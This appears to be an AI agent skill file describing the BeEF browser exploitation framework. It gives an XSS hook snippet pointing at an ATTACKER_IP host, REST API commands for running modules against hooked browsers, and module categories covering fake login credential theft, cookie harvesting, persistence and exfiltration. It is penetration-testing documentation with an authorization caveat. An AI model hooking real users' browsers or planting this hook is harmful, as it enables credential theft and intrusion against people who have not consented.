---
name: beef-xss
description: Use this skill whenever a task involves browser exploitation, hooking a victim browser via XSS, post-XSS attack chains, the BeEF framework, JavaScript hook payloads, social-engineering a browser, harvesting credentials through a fake login in the browser, pivoting through a hooked browser, or any mention of beef / beef-xss directly. Trigger on phrases like "hook the browser", "exploit this XSS", "BeEF hook", "browser exploitation", "pivot through the victim's browser", "fake login popup", or any task where a stored/reflected XSS needs to be weaponized into an interactive browser session.
---

# BeEF (Browser Exploitation Framework)

## What It Is

BeEF is a penetration-testing framework that turns a cross-site-scripting (XSS) flaw into an interactive foothold inside a victim's browser. The target executes a small JavaScript `hook.js`; that browser then "checks in" to the BeEF server, which can run command modules against it — fingerprinting, social-engineering popups, credential theft, network recon from inside the browser, and pivoting.

**Check installed:** `beef-xss --version` (or `which beef-xss`)
**No root strictly required**, but the default Kali service binds web/UI ports and may need elevated rights depending on config. BeEF is a long-running service, not a one-shot command.

---

## How It Works

1. **Server starts** — BeEF launches a control server: a web admin UI (default `http://127.0.0.1:3000/ui/panel`) and a hook/communication endpoint (default port `3000`, path `/hook.js`).
2. **Hook delivery** — you get a target to load `<script src="http://<beef-host>:3000/hook.js"></script>`, usually via a stored/reflected XSS or a malicious page.
3. **Browser checks in** — the hooked browser polls the server and appears as an "online browser" in the panel, with auto-collected details (browser, OS, plugins, cookies).
4. **Command modules** — you run modules against the hooked browser (information gathering, social engineering, network, exploits). Each module's result returns to the panel.
5. **REST API** — everything in the UI is also driveable via the REST API using a session token, which is how an agent should automate BeEF.

**Default behavior** (`beef-xss`): starts the service with credentials from `config.yaml` (Kali prompts to set a password on first run) and serves the panel + `hook.js` on port 3000.

---

## Agent Integration — Hannibal

- **Invoke:** start the service (`beef-xss` or `sudo beef-xss`) as a background/long-running process; then drive it via the **REST API**, not the GUI. Authenticate to `POST /api/admin/login` to get a token.
- **Privileges:** runs as a service; default ports must be free. Don't expect a one-shot exit — it stays resident until stopped.
- **Timeouts:** the server runs indefinitely. API calls return in <1s. A hooked browser only stays controllable while the victim's tab is open — treat sessions as ephemeral.
- **Exit codes:** the `beef-xss` launcher returning is about service startup, not attack success. Real status comes from the REST API (hooked-browser count, module results).
- **Nothing found vs failure:** "no hooked browsers" means the hook hasn't fired (delivery problem), not that BeEF failed. Query `GET /api/hooks?token=...` to confirm.
- **Cleanup:** stop the service (`sudo beef-xss-stop` / `systemctl stop beef-xss`). Hooks die when the victim closes the tab; remove any injected `hook.js` from the XSS sink. The BeEF DB persists session history — clear if needed.
- **Chain output to:** an XSS-delivery tool (sqlmap/xsstrike/wfuzz/Burp to plant the hook), Metasploit (browser_autopwn / payloads referenced by BeEF modules), responder/bettercap (network-side MITM to inject the hook).

---

## Decision Tree — Pick Your Command

| Goal | Action |
|------|--------|
| Stand up the framework | `sudo beef-xss` (then open the panel URL it prints) |
| Get the hook snippet | `<script src="http://<beef-host>:3000/hook.js"></script>` |
| Automate (agent) | REST API — login for a token, then call `/api/hooks`, `/api/modules` |
| List hooked browsers | `GET /api/hooks?token=<t>` |
| Run a module on a hook | `POST /api/modules/<session>/<module_id>?token=<t>` |
| Change credentials/ports | edit `config.yaml` before start |
| Stop everything | `sudo beef-xss-stop` |

---

## Key Files & Endpoints

| Item | Default |
|------|---------|
| Admin UI panel | `http://127.0.0.1:3000/ui/panel` |
| Hook script | `http://<beef-host>:3000/hook.js` |
| Comms/REST port | `3000` |
| Main config | `/usr/share/beef-xss/config.yaml` (Kali) |
| Service control | `beef-xss`, `beef-xss-stop` |

---

## REST API (how an agent drives BeEF)

| Call | Purpose |
|------|---------|
| `POST /api/admin/login` | Body `{"username","password"}` → returns `{"token"}` |
| `GET /api/hooks?token=<t>` | List online/offline hooked browsers + session IDs |
| `GET /api/hooks/<session>?token=<t>` | Details for one hooked browser |
| `GET /api/modules?token=<t>` | List available command modules + IDs |
| `POST /api/modules/<session>/<module_id>?token=<t>` | Run a module (JSON body = module params) |
| `GET /api/modules/<session>/<module_id>/<cmd_id>?token=<t>` | Fetch a module's result |

---

## Module Categories

| Category | Examples / use |
|----------|----------------|
| Browser | Fingerprint browser, detect plugins, get cookies |
| Host | Detect OS, get internal IP, screenshot (where supported) |
| Social Engineering | Fake notification/login dialogs, "pretty theft" credential prompts, clippy |
| Network | Ping sweep, port scan, detect Tor, DNS enumeration from the browser |
| Exploits | Launch browser/router exploits, integrate with Metasploit |
| Persistence | Keep the hook alive across navigation (pop-under, man-in-the-browser) |
| Exfiltration | Harvest stored data, form values |

> Module availability and exact IDs depend on the install — enumerate them via `GET /api/modules` rather than hard-coding.

---

## Common Commands

```bash
# Start BeEF (foreground service; prints panel URL + hook URL)
sudo beef-xss

# Hook snippet to inject via your XSS sink (stored/reflected)
# <script src="http://ATTACKER_IP:3000/hook.js"></script>

# --- Drive via REST API ---
# 1) Authenticate, capture token
TOKEN=$(curl -s -H 'Content-Type: application/json' \
  -d '{"username":"beef","password":"YOUR_PASS"}' \
  http://127.0.0.1:3000/api/admin/login | python3 -c 'import sys,json;print(json.load(sys.stdin)["token"])')

# 2) List hooked browsers
curl -s "http://127.0.0.1:3000/api/hooks?token=$TOKEN" | python3 -m json.tool

# 3) List modules (find the module_id you want)
curl -s "http://127.0.0.1:3000/api/modules?token=$TOKEN" | python3 -m json.tool

# 4) Run a module against a hooked session
curl -s -H 'Content-Type: application/json' -d '{}' \
  "http://127.0.0.1:3000/api/modules/<SESSION>/<MODULE_ID>?token=$TOKEN"

# Stop the service when done
sudo beef-xss-stop
```

---

## Caveats

- **Authorization required.** Hooking a browser is active exploitation of a real user. Only use against targets and users explicitly in scope for an authorized engagement.
- BeEF is a **service, not a one-shot** — an agent must background it and poll the REST API; don't wait on the process to "finish."
- A hooked browser is **only controllable while the tab stays open**; sessions vanish on navigation/close unless persistence modules are used.
- Default credentials/ports are well known — change `config.yaml` and never expose port 3000 to untrusted networks.
- Many exploit modules are **browser/version-specific** and may not fire; enumerate modules dynamically and treat failures as expected.
- Delivery is the hard part: BeEF does not create the XSS — it weaponizes one you already have. Confirm with `beef-xss --help` and the panel for your build's exact options.
